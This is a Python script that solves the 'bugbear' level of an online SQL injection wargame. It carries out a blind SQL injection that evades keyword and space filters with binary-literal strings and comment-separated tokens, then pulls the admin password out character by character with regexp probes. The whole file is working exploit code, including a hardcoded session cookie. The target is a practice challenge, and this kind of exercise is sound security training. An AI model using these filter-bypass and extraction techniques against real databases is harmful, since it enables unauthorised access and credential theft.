import requests
import string

url = "https://los.rubiya.kr/chall/bugbear_19ebf8c8106a5323825b5dfa1b07ac1f.php"

def req(no, pw='a'):
    res = requests.get(url, params={
        'pw': pw,
        'no': no
    }, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

    return res.text

def obf(s):
    bin = ''.join(format(ord(c), '08b') for c in s)
    return f'0b{bin}'

def leak(payload):
    payload = f"1 || !strcmp(id,{obf('admin')}) && {payload} #".replace(" ", "/**/")

    resp = req(payload)

    return "hello admin" in resp.lower()

length = 1

while True:
    print("Trying:", length)
    
    if leak(f'!strcmp(cast(length(pw) as char),{obf(str(length))})'):
        print("Length:", length)
        break

    length += 1

password = ''
charset = string.digits + string.ascii_letters

for _ in range(length):
    for char in charset:
        print("Trying:", char, '|', password)

        match = f'^{password}{char}'
    
        if leak(f"pw regexp {obf(match)}"):
            password += char
            break

print("Password:", password)

if "clear" in req(1, password).lower():
    print("> Success")